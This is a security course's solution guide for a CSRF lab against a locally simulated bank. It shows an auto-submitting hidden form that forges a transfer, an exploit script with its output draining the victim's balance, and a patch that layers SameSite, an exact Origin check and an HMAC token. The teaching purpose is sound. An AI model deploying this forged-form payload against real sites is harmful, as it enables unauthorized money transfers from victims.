# Solution — Lab 08.2 CSRF: forging a bank transfer

> **Spoiler warning.** This is the complete answer. Try the hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 30–45 min · **Where to run it:** any Linux/macOS shell with Python 3 (stdlib only). No real browser or network.
> All commands are run from the lab directory unless stated otherwise:
> `modules/08-client-side/labs/csrf-bank-transfer`
>
> This lab is driven by a Python browser model (`exploit/csrf_browser.py`), so you run `exploit.py`, not `curl`. The model treats the bank as `https://app.bank.example` so "same-site" vs "cross-site" is meaningful.

---

## 1. The bug in one paragraph

`vulnerable/server.py` decides a `POST /transfer` is genuine using the **session cookie alone** (line 78: `f = self.form()  # BUG: no token, no origin check`). The browser attaches that cookie automatically to *any* request to the bank, including a form submitted by a page the attacker controls. The cookie is even `SameSite=None` (line 72, "so the embedded widget works"), so it rides along on cross-site POSTs. That's Cross-Site Request Forgery: a page on `evil.example` auto-submits a hidden form to `/transfer`, the victim's browser sends it with the victim's cookie, and the bank moves the money. The attacker never reads any response (the Same-Origin Policy blocks that), and doesn't need to — the side effect happens server-side.

## 2. Background you need

Read [Module 08 README, §7 Cross-Site Request Forgery (CSRF)](../../README.md#7-cross-site-request-forgery-csrf), especially §7.3 "The three modern defenses".

Core idea — **ambient authority**:
```
victim (logged in to bank)            attacker page https://evil.example
     │ visits ───────────────────────► <form action=https://bank/transfer method=POST>
     │                                   <input name=to value=mallory><input name=amount value=300>
     │                                  <script>form.submit()</script>
     │ POST /transfer  Cookie: session=VICTIM ───────► bank: "valid session → do it"
```
The browser adds the cookie because it belongs to the bank's origin, regardless of which site *initiated* the request. CSRF defenses each remove one assumption the attack relies on.

Two "site" facts that matter here:
- **Same-site ≠ same-origin.** `blog.bank.example` and `app.bank.example` are different *origins* but the same *site* (same registrable domain `bank.example`). `SameSite` cookies are sent between them.
- **Forbidden headers.** Page JavaScript cannot set `Origin` or `Sec-Fetch-*`; the browser controls them. So the server can trust them to say who initiated a request.

The three attackers and the layer that stops each:

| Attacker | Why SameSite isn't enough | Stopped by |
|---|---|---|
| `https://evil.example` (cross-site) | — | `SameSite=Lax`: cookie not attached |
| `https://blog.bank.example` (same-site sibling) | It *is* same-site, so the cookie is sent | exact-`Origin` / `Sec-Fetch-Site` check |
| sibling on a legacy browser (no `Origin`/`Sec-Fetch-*`) | Those headers are absent | synchronizer CSRF token |

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable bank and run the attack

```bash
# dir: modules/08-client-side/labs/csrf-bank-transfer
python3 vulnerable/server.py 19082 &
echo $!
python3 exploit/exploit.py 19082; echo "exit code: $?"
```
Real output:
```
[*] cross-site attacker https://evil.example: cookie attached=True -> 200 sent 300 to mallory
[*] same-site attacker (compromised subdomain) https://blog.bank.example: cookie attached=True -> 200 sent 300 to mallory
[*] same-site attacker, legacy browser (no Origin/Sec-Fetch) https://blog.bank.example: cookie attached=True -> 200 sent 300 to mallory
[*] victim balance 1000 -> 100
EXPLOIT SUCCEEDED: forged transfer executed
exit code: 0
```
**What it means:** all three attacker pages succeeded. `cookie attached=True` even for `evil.example`, because the vulnerable cookie is `SameSite=None`. The victim's balance fell from 1000 to 100 (three transfers of 300).

### Step 2 — Read what the server trusts

The transfer handler (`vulnerable/server.py` lines 74–85):
```python
if self.path == "/transfer":
    u = self.user()                 # from the session cookie
    if not u:
        return self.send(401, "login first")
    f = self.form()                 # BUG: no token, no origin check
    to, amount = f.get("to"), int(f.get("amount", "0"))
    ...
    BALANCES[u] -= amount; BALANCES[to] += amount
```
The only proof of intent is `self.user()`, which reads the cookie. Anything a third-party page can make the browser send (a form POST) is accepted.

### Step 3 — The attacker page (answer to LAB.md Step 2)

```html
<form id=f method=POST action="https://app.bank.example/transfer">
  <input name=to value=mallory><input name=amount value=300>
</form><script>f.submit()</script>
```
The victim just has to load this page while logged in. `exploit.py` runs this through `csrf_browser.Browser.submit_form()` from two origins (and a legacy variant), so cookie attachment, `Origin` and `Sec-Fetch-*` behave as a real browser would.

### Step 4 — Confirm the legitimate flow still works on the vulnerable server

```bash
python3 exploit/exploit.py 19082 --legit; echo "exit code: $?"
```
```
legit transfer -> 200 sent 10 to mallory; balance 100 -> 90
exit code: 0
```
(The balance starts at 100 because Step 1 already drained it; the in-memory state persists until you restart the server.) Stop it:
```bash
kill %1
```

### Step 5 — Run the attack against the patched bank

```bash
python3 patched/server.py 19082 &
python3 exploit/exploit.py 19082; echo "exit code: $?"
```
Real output:
```
[*] cross-site attacker https://evil.example: cookie attached=False -> 401 login first
[*] same-site attacker (compromised subdomain) https://blog.bank.example: cookie attached=True -> 403 CSRF check failed: Origin 'https://blog.bank.example' not allowed
[*] same-site attacker, legacy browser (no Origin/Sec-Fetch) https://blog.bank.example: cookie attached=True -> 403 CSRF check failed: bad token
[*] victim balance 1000 -> 1000
EXPLOIT FAILED
exit code: 1
```

**This is the whole lesson in three lines** — read each attacker and the layer that stopped it:

```
 cross-site evil.example   ──► cookie attached=False      ← SameSite=Lax (layer 1)
                                → 401 "login first" (no session at all)

 sibling blog.bank.example ──► cookie attached=True       SameSite can't help: same site
                                → 403 Origin not allowed  ← exact-Origin check (layer 2)

 sibling, legacy browser   ──► cookie attached=True, no Origin/Sec-Fetch headers
                                → 403 bad token           ← synchronizer token (layer 3)
```

Balance unchanged: no transfer went through. `exit code: 1` here means "EXPLOIT FAILED", which is what we expect.

### Step 6 — Confirm the real form still works, then stop

```bash
python3 exploit/exploit.py 19082 --legit; echo "exit code: $?"
kill %1
```
```
legit transfer -> 200 sent 10 to mallory; balance 1000 -> 990
exit code: 0
```
The legitimate user, who *can* read their own transfer form and therefore the token, and whose browser sends `Origin: https://app.bank.example` and `Sec-Fetch-Site: same-origin`, passes all three checks.

## 4. The exploit, explained

`exploit/exploit.py`:
```python
b = Browser(port)
(st, _), _ = b.first_party("POST", "/login", {"user": "victim", "password": "victim-pw"})
start = balance(b)
```
The victim logs in on the bank's own site; the browser stores the session cookie.

```python
attacks = [
    ("cross-site attacker", "https://evil.example", False),
    ("same-site attacker (compromised subdomain)", "https://blog.bank.example", False),
    ("same-site attacker, legacy browser (no Origin/Sec-Fetch)", "https://blog.bank.example", True),
]
for label, origin, legacy in attacks:
    (st, body), cookie_sent = b.submit_form(origin, "POST", "/transfer",
                                            {"to": "mallory", "amount": "300"}, legacy=legacy)
```
Each entry is one attacker page. `legacy=True` models an old browser that sends no `Origin`/`Sec-Fetch-*`, isolating the token defense.

Success is measured by **money moving**, not by any response the attacker reads:
```python
end = balance(b)
if end is not None and end < start:
    print("EXPLOIT SUCCEEDED: forged transfer executed")
```

The browser model does the important parts. Cookie attachment (`csrf_browser.py`):
```python
if not same_site:
    if c["samesite"] == "strict": continue
    if c["samesite"] == "lax":
        lax_ok   = top_level and method == "GET"
        lax_post = top_level and method == "POST" and not c["explicit"] and time.time()-c["set_at"] < 120
        if not (lax_ok or lax_post): continue
```
This is why `SameSite=Lax` drops the cookie on a cross-site POST, and also encodes Chrome's 2-minute "Lax+POST" exception that applies only to cookies set *without* an explicit SameSite. Forbidden headers the page can't forge:
```python
headers["Sec-Fetch-Site"] = self._fetch_metadata(initiator)   # same-origin / same-site / cross-site
if method == "POST" and not legacy:
    headers["Origin"] = initiator
```

## 5. The fix, explained

Key diff (`diff -u vulnerable/server.py patched/server.py`, trimmed):

```diff
+APP_ORIGIN = os.environ.get("APP_ORIGIN", "https://app.bank.example")
+CSRF_KEY = os.urandom(32)
+COOKIE = "__Host-session"
+
+def csrf_token(session_id):
+    return hmac.new(CSRF_KEY, session_id.encode(), hashlib.sha256).hexdigest()
 ...
+    def origin_ok(self):
+        origin = self.headers.get("Origin")
+        if origin is not None and origin != APP_ORIGIN:
+            return False, f"Origin {origin!r} not allowed"
+        site = self.headers.get("Sec-Fetch-Site")
+        if site is not None and site != "same-origin":
+            return False, f"Sec-Fetch-Site={site}"
+        return True, "ok"
 ...
     # GET /transfer now embeds the token:
+        f'<input type="hidden" name="csrf_token" value="{csrf_token(sid)}">'
 ...
     # POST /login:
-            return ... f"session={tok}; Path=/; HttpOnly; Secure; SameSite=None")
+            return ... f"{COOKIE}={tok}; Path=/; Secure; HttpOnly; SameSite=Lax")
     # POST /transfer:
+            ok, why = self.origin_ok()
+            if not ok:
+                return self.send(403, f"CSRF check failed: {why}")
+            if not hmac.compare_digest(f.get("csrf_token", ""), csrf_token(sid)):
+                return self.send(403, "CSRF check failed: bad token")
```

| Layer | What it removes | Which attacker it stops |
|---|---|---|
| **`__Host-session; Secure; HttpOnly; SameSite=Lax`** | The browser no longer attaches the cookie to cross-site POSTs. `__Host-` also stops a sibling subdomain from *planting* a session cookie (login CSRF / fixation). | cross-site `evil.example` (→ no cookie → 401) |
| **`origin_ok()`: exact `Origin` + `Sec-Fetch-Site`** | A same-site sibling sends the cookie, but its `Origin` is `https://blog.bank.example`, not the exact app origin. These headers are forbidden to page JS, so they can't be forged. | same-site sibling (→ 403 Origin) |
| **HMAC synchronizer token** | A secret in the form the attacker can't read (SOP). HMAC-binding it to the session means the attacker's *own* valid token is useless for the victim. Works even when `Origin`/`Sec-Fetch-*` are absent. | legacy-browser sibling (→ 403 bad token) |
| `hmac.compare_digest` on login password + `origin_ok()` on `/login` | Constant-time compare; blocks login CSRF. | — |

Each attacker in Step 5 fails at a *different* layer, which proves the layers are independent — exactly what LAB.md Step 3 asks you to confirm.

**What it still does NOT cover:**
- **XSS on `https://app.bank.example`.** Script running on the bank's own origin can read the token and the browser sends the right `Origin`. CSRF defenses assume no XSS (that's §2 of this module).
- **State-changing GETs.** `SameSite=Lax` *does* attach the cookie to top-level GET navigations, so `GET /logout` or `<img src=/admin/delete?id=1>` is not protected. Never change state on GET.
- **Absent headers on high-value actions.** The code treats "Origin absent" as allowed (for user-typed navigations); that's why the token layer exists as the backstop.

## 6. Verify

```bash
# dir: modules/08-client-side/labs/csrf-bank-transfer   (stop any server on 19082 first)
bash test.sh; echo "exit code: $?"
```
Real output (trimmed):
```
== exploit vs vulnerable ==
[*] cross-site attacker https://evil.example: cookie attached=True -> 200 sent 300 to mallory
[*] same-site attacker (compromised subdomain) https://blog.bank.example: cookie attached=True -> 200 sent 300 to mallory
[*] same-site attacker, legacy browser (no Origin/Sec-Fetch) https://blog.bank.example: cookie attached=True -> 200 sent 300 to mallory
[*] victim balance 1000 -> 100
EXPLOIT SUCCEEDED: forged transfer executed
== exploit vs patched ==
[*] cross-site attacker https://evil.example: cookie attached=False -> 401 login first
[*] same-site attacker (compromised subdomain) https://blog.bank.example: cookie attached=True -> 403 CSRF check failed: Origin 'https://blog.bank.example' not allowed
[*] same-site attacker, legacy browser (no Origin/Sec-Fetch) https://blog.bank.example: cookie attached=True -> 403 CSRF check failed: bad token
[*] victim balance 1000 -> 1000
EXPLOIT FAILED
== functional check vs patched ==
legit transfer -> 200 sent 10 to mallory; balance 1000 -> 990
PASS: exploit succeeds on vulnerable, fails on patched
exit code: 0
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Exploit prints a traceback instead of a verdict | Edited `csrf_browser.py` or wrong Python | Use stock files and `python3` |
| On the vulnerable server `cookie attached=False` for evil.example | You changed the cookie to SameSite=Lax | The vulnerable cookie must be `SameSite=None`; that's the bug |
| Patched server lets the sibling through | Your `origin_ok` compares *site* not *origin*, or allows absent `Sec-Fetch-Site`=cross-site | Compare the exact `Origin` string to `APP_ORIGIN`; reject `Sec-Fetch-Site` != `same-origin` |
| Legit transfer fails on patched (403 bad token) | The form's token isn't read, or not HMAC-bound to the same session | Embed `csrf_token(sid)` in GET /transfer and compare in POST with `compare_digest` |
| Legit transfer fails (401) | `__Host-` cookie rejected because not `Secure`/`Path=/`/has `Domain` | `__Host-` requires `Secure`, `Path=/`, and no `Domain` |
| Balance "wrong" between runs | Server keeps state in memory across requests | Restart the server to reset balances |
| `Address already in use` | Old server still on 19082 | `kill %1` or `pkill -f "server.py 19082"` |

## 8. Check your understanding

1. Why doesn't the attacker need to read the bank's response for CSRF to work?
   <details><summary>Answer</summary>CSRF targets a <em>side effect</em> (money moving) that happens on the server when the forged request arrives with the victim's cookie. The Same-Origin Policy blocks reading the response, but the write already happened.</details>

2. `blog.bank.example` is a sibling subdomain. Why can't `SameSite` stop it, and what does?
   <details><summary>Answer</summary>SameSite is about <em>site</em> (registrable domain). <code>blog.bank.example</code> and <code>app.bank.example</code> share the site <code>bank.example</code>, so the cookie is sent. The exact-<code>Origin</code>/<code>Sec-Fetch-Site</code> check distinguishes them because it compares the full origin.</details>

3. Why can the server trust the `Origin` and `Sec-Fetch-Site` headers?
   <details><summary>Answer</summary>They are "forbidden headers": the browser sets them and page JavaScript cannot override or forge them. So their value reliably reflects who initiated the request.</details>

4. Why is the CSRF token an HMAC of the session id rather than a random value stored server-side?
   <details><summary>Answer</summary>It binds the token to the session with no server-side storage, and makes an attacker's own valid token (from their account/session) useless against the victim's session. A plain random value would also work but needs storage and must still be unreadable cross-origin.</details>

5. The patched cookie is `SameSite=Lax`. Does that protect `GET /logout` if it existed?
   <details><summary>Answer</summary>No. Lax still attaches cookies to top-level GET navigations, so a cross-site link or <code>&lt;img&gt;</code> to a state-changing GET would carry the session. The rule: never change state on GET (and the Origin/token checks also apply to it).</details>
